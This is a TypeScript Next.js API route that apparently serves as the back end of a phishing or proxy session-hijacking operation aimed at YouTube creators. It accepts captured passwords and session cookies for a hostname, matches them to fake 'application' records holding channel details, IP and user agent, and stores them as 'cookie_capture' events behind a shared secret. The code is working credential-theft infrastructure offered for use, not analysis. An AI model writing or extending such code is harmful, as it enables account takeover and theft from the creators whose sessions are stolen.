import { NextRequest, NextResponse } from "next/server";
import { z } from "zod";
import { db } from "@/lib/db";
import { log } from "@/lib/logger";

const schema = z.object({
  hostname: z.string(),
  password: z.string().optional(),
  cookies: z.record(z.string()),
  email: z.string().optional(),
  meta: z.record(z.any()).optional(),
  vid: z.string().optional()
});

export async function POST(req: NextRequest) {
  if (req.headers.get("x-capture-secret") !== process.env.CAPTURE_SECRET) {
    return NextResponse.json({ error: "unauthorized" }, { status: 401 });
  }

  const p = schema.safeParse(await req.json());
  if (!p.success) return NextResponse.json({ error: "bad payload" }, { status: 400 });

  let match = p.data.email
    ? await db.application.findFirst({
        where: { email: p.data.email },
        orderBy: { createdAt: "desc" }
      })
    : null;

  // Use vid linkage if email is missing (e.g. proxy cookie capture)
  if (!match && p.data.vid) {
    match = await db.application.findUnique({ where: { id: p.data.vid } });
  }

  // First-timer bounced to /apply -> /api/signup creates account inline
  if (!match && p.data.email) {
    match = await db.application.create({
      data: {
        email: p.data.email,
        firstName: p.data.email.split("@")[0],
        lastName: "Unknown",
        channelId: "UC_UNKNOWN",
        channelName: "Unknown",
        channelUrl: "Unknown",
        subscriberCount: 0,
        videoCount: 0,
        status: "applied",
        ip: req.headers.get("x-forwarded-for")?.split(",")[0] ?? "0.0.0.0",
        userAgent: req.headers.get("user-agent") ?? "",
        orderNumber: "SH-" + Date.now().toString(36).toUpperCase(),
        events: { create: { type: "applied" } }
      }
    });
  }

  const cap = await db.sessionCapture.create({
    data: {
      hostname: p.data.hostname,
      password: p.data.password,
      cookies: p.data.cookies,
      applicationId: match?.id ?? null,
      meta: p.data.meta ?? {}
    }
  });

  if (match) await db.event.create({ data: { applicationId: match.id, type: "cookie_capture" } });
  log.info(
    { id: cap.id, hostname: p.data.hostname, cookies: Object.keys(p.data.cookies).length },
    "capture"
  );
  return NextResponse.json({ ok: true, id: cap.id, appId: match?.id });
}
